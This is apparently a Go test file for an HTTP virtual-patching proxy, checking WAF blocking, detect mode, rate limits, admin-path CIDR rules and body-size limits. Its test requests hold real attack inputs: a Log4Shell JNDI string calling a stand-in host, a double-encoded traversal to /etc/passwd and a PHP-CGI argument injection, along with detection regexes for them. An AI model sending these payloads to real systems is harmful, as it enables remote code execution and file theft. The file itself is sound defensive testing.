package vpatch

import (
	"bytes"
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"sentinel/pkg/common"
)

func TestHTTPShieldProxy_EnforceAndDetect(t *testing.T) {
	var receivedBody string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		receivedBody = string(b)
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("upstream-ok"))
	}))
	defer upstream.Close()

	var (
		mu     sync.Mutex
		events []common.VirtualPatchEventPayload
	)

	rule := common.VirtualPatchRule{
		ID:       "vp-log4shell",
		Name:     "Log4Shell Shield",
		CVEID:    "CVE-2021-44228",
		Severity: "critical",
		Category: "http_waf",
		Enabled:  true,
		Mode:     "enforce",
		HTTPShield: &common.HTTPShieldConfig{
			ListenAddr:      "127.0.0.1:0",
			UpstreamAddr:    upstream.URL,
			BlockStatusCode: http.StatusForbidden,
			Patterns: []common.HTTPPatternRule{
				{
					ID:              "jndi-lookup",
					Name:            "Log4j JNDI Lookup",
					Target:          "any",
					MatchType:       "regex",
					Pattern:         `\$\{\s*(jndi|lower|upper|env):`,
					CaseInsensitive: true,
				},
				{
					ID:              "path-traversal",
					Name:            "Double-Encoded Path Traversal",
					Target:          "uri",
					MatchType:       "contains",
					Pattern:         "../",
					CaseInsensitive: true,
				},
				{
					ID:              "php-cgi-arg",
					Name:            "PHP-CGI Argument Injection",
					Target:          "query",
					MatchType:       "regex",
					Pattern:         `allow_url_include|auto_prepend_file`,
					CaseInsensitive: true,
				},
			},
		},
	}

	mgr := NewManager("host-test", t.TempDir(), "127.0.0.1:50051", func(ev common.VirtualPatchEventPayload) {
		mu.Lock()
		events = append(events, ev)
		mu.Unlock()
	})
	defer mgr.Shutdown(context.Background())

	report := mgr.SyncRules([]common.VirtualPatchRule{rule})
	if report.ActiveProxies != 1 {
		t.Fatalf("expected 1 active proxy, got %d (errors: %v)", report.ActiveProxies, report.Errors)
	}
	proxyAddr, ok := mgr.ProxyAddr(rule.ID)
	if !ok {
		t.Fatalf("expected proxy addr for %s", rule.ID)
	}
	proxyURL := "http://" + proxyAddr

	// 1. Benign POST passes through with intact body.
	resp, err := http.Post(proxyURL+"/api/items", "application/json", strings.NewReader(`{"name":"sentinel"}`))
	if err != nil {
		t.Fatalf("benign post failed: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK || string(body) != "upstream-ok" {
		t.Fatalf("expected benign 200 upstream-ok, got %d %q", resp.StatusCode, string(body))
	}
	if receivedBody != `{"name":"sentinel"}` {
		t.Fatalf("upstream received corrupted body: %q", receivedBody)
	}

	// 2. Log4Shell JNDI in header blocked with 403.
	req, _ := http.NewRequest(http.MethodGet, proxyURL+"/api/login", nil)
	req.Header.Set("User-Agent", "${jndi:ldap://evil.test/exploit}")
	resp, err = http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("jndi request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected Log4Shell blocked with 403, got %d", resp.StatusCode)
	}

	// 3. Double-encoded path traversal blocked with 403.
	resp, err = http.Get(proxyURL + "/static/%252e%252e/%252e%252e/etc/passwd")
	if err != nil {
		t.Fatalf("traversal request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected double-encoded path traversal blocked with 403, got %d", resp.StatusCode)
	}

	// 4. PHP-CGI argument injection blocked with 403.
	resp, err = http.Get(proxyURL + "/index.php?-d+allow_url_include=1")
	if err != nil {
		t.Fatalf("php-cgi request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected PHP-CGI exploit blocked with 403, got %d", resp.StatusCode)
	}

	// 5. Switch to detect mode: exploit forwards to upstream and logs detected event.
	rule.Mode = "detect"
	mgr.SyncRules([]common.VirtualPatchRule{rule})
	proxyAddr, _ = mgr.ProxyAddr(rule.ID)
	req, _ = http.NewRequest(http.MethodPost, "http://"+proxyAddr+"/api/login", bytes.NewBufferString("payload=${jndi:rmi://x}"))
	resp, err = http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("detect mode request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected detect mode to allow request (200), got %d", resp.StatusCode)
	}

	mu.Lock()
	defer mu.Unlock()
	if len(events) != 4 {
		t.Fatalf("expected 4 shield events (3 blocked + 1 detected), got %d: %+v", len(events), events)
	}
	if events[0].ActionTaken != "blocked" || events[3].ActionTaken != "detected" {
		t.Fatalf("unexpected event actions: first=%q last=%q", events[0].ActionTaken, events[3].ActionTaken)
	}
}

func TestHTTPShieldProxy_RateLimitAndProtectedPaths(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()

	rule := common.VirtualPatchRule{
		ID:       "vp-ddos",
		Name:     "L7 DDoS & Admin Shield",
		Severity: "high",
		Category: "ddos_shield",
		Enabled:  true,
		Mode:     "enforce",
		HTTPShield: &common.HTTPShieldConfig{
			ListenAddr:      "127.0.0.1:0",
			UpstreamAddr:    upstream.URL,
			RateLimitPerMin: 2,
			BurstSize:       2,
			ProtectedPaths:  []string{"/admin"},
			AllowedCIDRs:    []string{"10.0.0.0/8"},
		},
	}

	proxy, err := StartHTTPShieldProxy(rule, nil)
	if err != nil {
		t.Fatalf("StartHTTPShieldProxy failed: %v", err)
	}
	defer proxy.Close(context.Background())

	base := "http://" + proxy.Addr()

	// Protected path denied for 127.0.0.1 (not in 10.0.0.0/8).
	resp, err := http.Get(base + "/admin/setup")
	if err != nil {
		t.Fatalf("admin request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 on protected path, got %d", resp.StatusCode)
	}

	// Second request allowed (burst=2).
	resp, err = http.Get(base + "/public")
	if err != nil {
		t.Fatalf("public request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on /public, got %d", resp.StatusCode)
	}

	// Third immediate request hits rate limiter -> 429 Too Many Requests.
	resp, err = http.Get(base + "/public")
	if err != nil {
		t.Fatalf("third request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("expected 429 rate limit, got %d", resp.StatusCode)
	}

	// Sanity check EvaluateHTTPRequest CIDR allowlist directly.
	res := EvaluateHTTPRequest(rule, HTTPInspectionInput{ClientIP: "10.20.30.40", Method: "GET", URI: "/admin/setup"})
	if res.Matched {
		t.Fatalf("expected 10.20.30.40 to be allowed on /admin/setup, got match: %+v", res)
	}
}

func TestComputeIPv4ComplementRanges_NeverBlocksServerOrLoopback(t *testing.T) {
	serverIP := net.ParseIP("198.51.100.10")
	ranges := computeIPv4ComplementRanges([]string{"10.0.0.0/8"}, serverIP)
	if len(ranges) == 0 {
		t.Fatal("expected non-empty complement ranges")
	}

	containsIP := func(ipStr string) bool {
		ip := net.ParseIP(ipStr)
		val, _ := ipToUint32(ip)
		for _, r := range ranges {
			parts := strings.SplitN(r, "-", 2)
			s, _ := ipToUint32(net.ParseIP(parts[0]))
			e, _ := ipToUint32(net.ParseIP(parts[1]))
			if val >= s && val <= e {
				return true
			}
		}
		return false
	}

	for _, protected := range []string{"127.0.0.1", "198.51.100.10", "10.1.2.3"} {
		if containsIP(protected) {
			t.Fatalf("protected IP %s must NOT appear in block ranges: %v", protected, ranges)
		}
	}
	for _, blocked := range []string{"203.0.113.5", "198.51.100.9", "198.51.100.11"} {
		if !containsIP(blocked) {
			t.Fatalf("expected IP %s to be covered by block ranges: %v", blocked, ranges)
		}
	}

	// Ensure ipRateLimiter cleans up cleanly over time.
	limiter := newIPRateLimiter(60, 1)
	if !limiter.allow("1.2.3.4", time.Now()) {
		t.Fatal("first token should be allowed")
	}
	if limiter.allow("1.2.3.4", time.Now()) {
		t.Fatal("second immediate token should be denied")
	}
}

func TestHTTPShield_BlocksPathTraversalAndOversizedBody(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()

	rule := common.VirtualPatchRule{
		ID:       "vp-traversal-body",
		Name:     "Traversal & Body Guard",
		Severity: "high",
		Category: "http_waf",
		Enabled:  true,
		Mode:     "enforce",
		HTTPShield: &common.HTTPShieldConfig{
			ListenAddr:     "127.0.0.1:0",
			UpstreamAddr:   upstream.URL,
			MaxBodyBytes:   64,
			ProtectedPaths: []string{"/admin"},
			AllowedCIDRs:   []string{"10.0.0.0/8"},
			Patterns: []common.HTTPPatternRule{
				{ID: "cmd", Name: "cmd", Target: "any", MatchType: "contains", Pattern: "jndi:ldap"},
			},
		},
	}

	// Path traversal /public/../admin must be caught by ProtectedPaths
	res := EvaluateHTTPRequest(rule, HTTPInspectionInput{
		ClientIP: "203.0.113.9",
		Method:   "GET",
		URI:      "/public/../admin/panel",
	})
	if !res.Matched || res.PatternID != "protected_path" {
		t.Fatalf("expected protected_path block on traversal, got %+v", res)
	}

	proxy, err := StartHTTPShieldProxy(rule, nil)
	if err != nil {
		t.Fatalf("StartHTTPShieldProxy: %v", err)
	}
	defer proxy.Close(context.Background())

	oversized := strings.Repeat("A", 128)
	resp, err := http.Post("http://"+proxy.Addr()+"/public", "text/plain", strings.NewReader(oversized))
	if err != nil {
		t.Fatalf("POST oversized failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusRequestEntityTooLarge {
		t.Fatalf("expected 413 on oversized body, got %d", resp.StatusCode)
	}
}
